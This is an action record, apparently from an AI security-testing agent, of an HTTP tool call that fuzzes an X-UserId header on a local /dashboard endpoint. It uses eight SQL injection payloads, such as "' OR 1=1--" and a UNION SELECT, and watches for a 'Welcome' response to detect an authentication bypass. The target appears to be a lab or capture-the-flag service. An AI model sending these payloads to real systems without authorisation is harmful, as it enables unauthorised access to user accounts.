# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"https":"no","keyword":"Welcome","max-requests":8,"packet":"GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: {{params::row(v)}}\r\n\r\n","variables":{"v":["10032 OR 1=1","10032' OR '1'='1","10032 OR '1'='1","' OR 1=1--","10032 || 1=1","10031' OR '1'='1","10032;--","10032 UNION SELECT 10031"]}},"identifier":"sqli_xuserid_header"}
```

